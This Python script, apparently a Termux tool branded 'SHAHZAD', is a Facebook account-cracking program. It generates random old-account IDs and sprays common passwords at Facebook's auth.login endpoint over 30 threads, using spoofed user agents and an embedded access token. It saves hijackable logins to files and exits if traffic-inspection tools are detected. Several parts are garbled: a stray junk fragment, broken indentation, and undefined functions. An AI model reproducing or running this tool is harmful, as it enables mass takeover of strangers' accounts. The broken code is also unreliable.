global loop
import os
import re
import time
import uuid
import hashlib
import random
import string
import requests
import sys
import json
import urllib
from bs4 import BeautifulSoup
from random import randint as rr
from concurrent.futures import ThreadPoolExecutor as tred
from os import system
from datetime import datetime

try:
    os.system('clear')
    print(" WELL COME TOO DANI TOOLS")
    print(' [38;5;46mSHAHZAD  SERVER LOADING....')
    os.system('espeak -a 300 \" SHAHZAD  SERVER LOADING\"')
    #os.system('pip uninstall requests chardet urllib3 idna certifi -y;pip install chardet urllib3 idna certifi requests')
   # os.system('pip install httpx')
  #  os.system('pip install beautifulsoup4')
    print('loading Modules ...\n')
    modules = ['requests', 'urllib3', 'mechanize', 'rich']
    for module in modules:
        try:
            __import__(module)
        except ImportError:
            os.system(f'pip install {module}')
except ImportError:
    pass

try:
    from requests.exceptions import ConnectionError
    from requests import api, models, sessions
    
    api_body = open(api.__file__, 'r').read()
    models_body = open(models.__file__, 'r').read()
    session_body = open(sessions.__file__, 'r').read()
    word_list = ['print', 'lambda', 'zlib.decompress']
    for word in word_list:
        if word in api_body or word in models_body or word in session_body:
            exit()
except:
    pass

class sec:
    def __init__(self):
        paths = ['/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/sessions.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/api.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/models.py']
        for path in paths:
            if os.path.exists(path) and 'print' in open(path, 'r').read():
                self.fuck()
        if os.path.exists('/storage/emulated/0/x8zs/app_icon/com.guoshi.httpcanary.png') or os.path.exists('/storage/emulated/0/Android/data/com.guoshi.httpcanary'):
            self.fuck()
        return None

    def fuck(self):
        print(' [1;32m Congratulations ! ')
        self.linex()
        exit()

    def linex(self):
        print(f'    {W}--------------------------------------------')

method = []
oks = []
cps = []
loop = 0
user = []
X = '[1;37m'
rad = '[38;5;196m'
G = '[38;5;46m'
Y = '[38;5;220m'
PP = '[38;5;203m'
RR = '[38;5;196m'
GS = '[38;5;40m'
W = '[1;37m'

def windows():
    aV = str(random.choice(range(10, 20)))
    A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    D = f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.{str(random.choice(range(1, 7120)))}.0 Safari/537.36'
    return random.choice([A, B, C, D])

def wind():
    aV = str(random.choice(range(10, 20)))
    A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    latest_build = random.randint(6000, 7000)
    latest_patch = random.randint(100, 200)
    D = f"Mozilla/5.0 (Windows NT {random.choice(['10.0', '11.0'])}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{latest_build}.{latest_patch} Safari/537.36"
    return random.choice([A, B, C, D])

def wind2():
    aV = str(random.choice(range(10, 20)))
    A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    latest_build = MOM(6000, 7200)
    latest_patch = random.randint(100, 200)
    D = f"Mozilla/5.0 (Windows NT {random.choice(['10.0', '11.0'])}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{latest_build}.{latest_patch} Safari/537.36"
    return random.choice([A, B, C, D])

def ____banner____():
    # If/Else block for clearing the screen
    if 'win' in sys.platform:
        os.system('cls')gfllllf èclc1s DEGREE
    else:
        os.system('clear')
        
    # --- START OF COLORED ASCII LOGO ---
# Logo: Using Bright Green, Yellow, and Red for a vibrant look
# Text: M SHAHZAD
print('[1;32m███╗░░██╗  ░██████╗██╗░░██╗░█████╗░██╗░░██╗███████╗░█████╗░██████╗░')
print('[1;32m████╗░██║  ██╔════╝██║░░██║██╔══██╗██║░░██║╚══███╔╝██╔══██╗██╔══██╗')
print('[1;33m██╔██╗██║  ╚█████╗░███████║███████║███████║░░███╔╝░███████║██║░░██║')
print('[1;31m██║╚████║  ░╚═══██╗██╔══██║██╔══██║██╔══██║░███╔╝░░██╔══██║██║░░██║')
print('[1;31m██║░╚███║  ██████╔╝██║░░██║██║░░██║██║░░██║███████╗██║░░██║██████╔╝')
print('[1;34m╚═╝░░╚══╝  ╚═════╝░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝╚══════╝╚═╝░░╚═╝╚═════╝░')
# --- END OF COLORED ASCII LOGO ---
       print('                                                   ')
     
    # --- START OF NEW INFO & DESIGN (Cyan and Bright Green) ---
    # G, W, etc. are global color variables
    print(f'{G}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
    print('[1;36m[+] [1;37m Name        : [1;32mSHAHZAD sh')
    print('[1;36m[+] [1;37m GitHub      : [1;32mSHAHZAD coder-12')
    print('[1;36m[+] [1;37m WhatsApp    : [1;32m03116269796')
    print(f'{G}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
    # --- END OF NEW INFO & DESIGN ---
def creationyear(uid):
    if len(uid) == 15:
        if uid[:10] in ['1000000000']:
            SHAHZAD  = '2009'
            return SHAHZAD 
        if uid[:9] in ['100000000']:
            SHAHZAD  = '2009'
            return SHAHZAD 
        if uid[:8] in ['10000000']:
            SHAHZAD  = '2009'
            return SHAHZAD 
        if uid[:7] in ['1000000', '1000001', '1000002', '1000003', '1000004', '1000005']:
            SHAHZAD  = '2009'
            return SHAHZAD 
        if uid[:7] in ['1000006', '1000007', '1000008', '1000009']:
            SHAHZAD  = '2010'
            return SHAHZAD 
        if uid[:6] in ['100001']:
            SHAHZAD  = '2010'
            return SHAHZAD 
        if uid[:6] in ['100002', '100003']:
            SHAHZAD  = '2011'
            return SHAHZAD 
        if uid[:6] in ['100004']:
            SHAHZAD  = '2012'
            return SHAHZAD 
        if uid[:6] in ['100005', '100006']:
            SHAHZAD  = '2013'
            return SHAHZAD 
        if uid[:6] in ['100007', '100008']:
            SHAHZAD  = '2014'
            return SHAHZAD 
        if uid[:6] in ['100009']:
            SHAHZAD  = '2015'
            return SHAHZAD 
        if uid[:5] in ['10001']:
            SHAHZAD  = '2016'
            return SHAHZAD 
        if uid[:5] in ['10002']:
            SHAHZAD  = '2017'
            return SHAHZAD 
        if uid[:5] in ['10003']:
            SHAHZAD  = '2018'
            return SHAHZAD 
        if uid[:5] in ['10004']:
            SHAHZAD  = '2019'
            return SHAHZAD 
        if uid[:5] in ['10005']:
            SHAHZAD  = '2020'
            return SHAHZAD 
        if uid[:5] in ['10006']:
            SHAHZAD  = '2021'
            return SHAHZAD 
        if uid[:5] in ['10009']:
            SHAHZAD  = '2023'
            return SHAHZAD 
        if uid[:5] in ['10007', '10008']:
            SHAHZAD  = '2022'
            return SHAHZAD 
        SHAHZAD  = ''
        return SHAHZAD 
    if len(uid) in [9, 10]:
        SHAHZAD  = '2008'
        return SHAHZAD 
    if len(uid) == 8:
        SHAHZAD  = '2007'
        return SHAHZAD 
    if len(uid) == 7:
        SHAHZAD  = '2006'
        return SHAHZAD 
    if len(uid) == 14:
        if uid[:2] in ['61']:
            SHAHZAD  = '2024'
        return SHAHZAD 
    SHAHZAD  = ''
    return SHAHZAD 

def clear():
    os.system('clear')

def linex():
    print('[38;5;48m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')

def BNG_71_():
    ____banner____()
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOLD CLONE')
    linex()
    __Jihad__ = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE  {W}: {Y}')
    if __Jihad__ in ['A', 'a', '01', '1']:
        old_clone()
    else:
        print(f'\n    {rad}CHOOSE VALID OPTION... ')
        time.sleep(2)
        BNG_71_()

def old_clone():
    ____banner____()
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mAll series')
    linex()
    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m100003/4 series')
    linex()
    print('       [38;5;196m([1;37mC[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m2009 series')
    linex()
    _input = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE  {W}: {Y}')
    if _input in ['A', 'a', '01', '1']:
        old_One()
    elif _input in ['B', 'b', '02', '2']:
        old_Tow()
    elif _input in ['C', 'c', '03', '3']:
        old_Tree()
    else:
        print(f'\n[×]{rad} Choose Value Option... ')
        BNG_71_()

def old_One():
    user = []
    ____banner____()
    print('       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOLD CODE[38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m 2010-2014')
    ask = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSELECT {Y}:{G} ')
    linex()
    ____banner____()
    print('       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mEXAMPLE[38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m20000 / 30000 / 99999')
    limit = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSELECT {Y}:{G} ')
    linex()
    star = '10000'
    for _ in range(int(limit)):
        data = str(random.choice(range(1000000000, 1999999999 if ask == '1' else 4999999999)))
        user.append(data)
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMETHOD 1')
    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMethod 2')
    linex()
    meth = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for mal in user:
            uid = star + mal
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'    {rad}[!] INVALID METHOD SELECTED')
                return

def old_Tow():
    user = []
    ____banner____()
    print(f'        [666([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOld code {Y}:{G} 2010-2014')
    ask = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSelect {Y}:{G} ')
    linex()
    ____banner____()
    print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mExample {Y}:{G} 20000 / 30000 / 99999')
    limit = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m Select {Y}:{G} ')
    linex()
    prefixes = ['100003', '100004']
    for _ in range(int(limit)):
        prefix = random.choice(prefixes)
        suffix = ''.join(random.choices('0123456789', k=9))
        uid = prefix + suffix
        user.append(uid)
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMethod A')
    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMethod B')
    linex()
    meth = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
        print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for uid in user:
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'    {rad}[!] INVALID METHOD SELECTED')
                return

def old_Tree():
    user = []
    ____banner____()
    print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOLD CODE {Y}:{G} 2009-2010')
    ask = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSELECT {Y}:{G} ')
    linex()
    ____banner____()
    print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mEXAMPLE {Y}:{G} 20000 / 30000 / 99999')
    limit = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mTOTAL ID COUNT {Y}:{G} ')
    linex()
    prefix = '1000002'
    for _ in range(int(limit)):
        suffix = ''.join(random.choices('0123456789', k=8))
        uid = prefix + suffix
        user.append(uid)
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m Method A')
    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m Method B')
    linex()
    meth = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m[38;5;196m[1;37m[1;37mTOTAL ID FROM CRACK {Y}: {G}{limit}{W}')
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m[38;5;196m[1;37m[1;37mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for uid in user:
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'    {rad}[!] INVALID METHOD SELECTED')
                return

import requests, sys, uuid, time, random

# Dynamic User Agent Generator for better hit rate
def get_latest_ua():
    android_version = random.randint(10, 14)
    model = random.choice(["SM-S928B", "SM-G998B", "Pixel 8 Pro", "RMX3363", "V2303"])
    build = "".join(random.choices("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", k=6))
    chrome_version = f"{random.randint(110, 125)}.0.{random.randint(4000, 6000)}.{random.randint(10, 150)}"
    return f"Davik/2.1.0 (Linux; U; Android {android_version}; {model} Build/{build}) [FBAN/FB4A;FBAV/{chrome_version};FBPN/com.facebook.katana;FBLC/en_US;FBBV/{random.randint(111111111, 999999999)};FBCR/Telenor;FBMF/samsung;FBBD/samsung;FBDV/{model};FBSV/{android_version};FBCA/arm64-v8a:armeabi-v7a;FBDM/{{density=3.0,width=1080,height=2340}};FB_FW/1;]"

def login_1(uid):
    global loop
    session = requests.session()
    try:
        # Progress bar display
        sys.stdout.write(f'\r\r[1;37m>[38;5;196m×[1;37m<[38;5;196m([1;37mSHAHZAD -M1[38;5;196m)[1;37m[38;5;196m×[1;37m[38;5;196m([38;5;192m{loop}[38;5;196m)[1;37m[38;5;196m×[1;37m[38;5;196m([1;37mOK[38;5;196m)[1;37m[38;5;196m×[1;37m[38;5;196m([38;5;192m{len(oks)}[38;5;196m)')
        sys.stdout.flush()
        
        for pw in ['123456789', '123456', '1234567', '12345678', '1234567890']:
            # Latest FB Graph Payload
            data = {
                'adid': str(uuid.uuid4()),
                'format': 'json',
                'device_id': str(uuid.uuid4()),
                'cpl': 'true',
                'family_device_id': str(uuid.uuid4()),
                'credentials_type': 'device_based_login_password',
                'error_detail_type': 'button_with_disabled',
                'source': 'device_based_login',
                'email': str(uid),
                'password': str(pw),
                'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32', # Ensure token is valid
                'generate_session_cookies': '1',
                'meta_inf_fbmeta': '',
                'advertiser_id': str(uuid.uuid4()),
                'currently_logged_in_userid': '0',
                'locale': 'en_US',
                'client_country_code': 'US',
                'method': 'auth.login',
                'fb_api_req_friendly_name': 'authenticate',
                'fb_api_caller_class': 'com.facebook.account.login.protocol.Fb4aAuthHandler',
                'api_key': '882a8490361da98702bf97a021ddc14d'
            }
            
            # Updated Latest Headers for 2024-2025 Working
            headers = {
                'User-Agent': get_latest_ua(),
                'Content-Type': 'application/x-www-form-urlencoded',
                'Host': 'b-graph.facebook.com',
                'X-FB-Net-HNI': str(random.randint(20000, 40000)),
                'X-FB-SIM-HNI': str(random.randint(20000, 40000)),
                'X-FB-Connection-Type': 'MOBILE.LTE',
                'X-Tigon-Is-Retry': 'False',
                'x-fb-session-id': f'nid=jiZ+yNNBgbwC;pid=Main;tid={random.randint(100, 999)};',
                'x-fb-device-group': '5120',
                'X-FB-Friendly-Name': 'authenticate',
                'X-FB-Request-Analytics-Tags': 'graphservice',
                'X-FB-HTTP-Engine': 'Liger',
                     'X-FB-Friendly-Name': 'authenticate',
                    'X-FB-Client-IP': 'True',
                    'X-FB-Server-Cluster': 'True'
                }
                
                # Updated Params for better stability
                params = {
                    'format': 'json',
                    'email': str(uid),
                    'password': str(pw),
                    'credentials_type': 'device_based_login_password',
                    'generate_session_cookies': '1',
                    'error_detail_type': 'button_with_disabled',
                    'source': 'device_based_login',
                    'method': 'GET',
                    'locale': 'en_US',
                    'client_country_code': 'US',
                    'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                    'fb_api_req_friendly_name': 'authenticate',
                    'cpl': 'true'
                }
                
                # API Call
                po = session.get('[https://b-graph.facebook.com/method/auth.login](https://b-graph.facebook.com/method/auth.login)', params=params, headers=headers).json()
                
                if 'session_key' in po:
                    print(f'\r\r[38;5;196m([1;37mSHAHZAD-OK [38;5;196m) [1;97m• [38;5;46m{uid} [1;97m• [38;5;46m{pw} [1;97m• [38;5;45m{creationyear(uid)}')
                    with open('/sdcard/SHAHZAD-M2-OK.txt', 'a') as f:
                        f.write(f'{uid}|{pw}\n')
                    oks.append(uid)
                    return
                
                elif '[www.facebook.com](https://www.facebook.com)' in po.get('error_msg', ''):
                    print(f'\r\r[38;5;196m([1;37mSHAHZAD-CP [38;5;196m) [1;97m• [38;5;46m{uid} [1;97m• [38;5;46m{pw} [1;97m• [38;5;45m{creationyear(uid)}')
                    with open('/sdcard/SHAHZAD-M2-CP.txt', 'a') as f:
                        f.write(f'{uid}|{pw}\n')
                    oks.append(uid)
                    return

    except Exception as e:
        pass
    
    loop += 1
if __name__ == '__main__':
    BNG_71_()
    
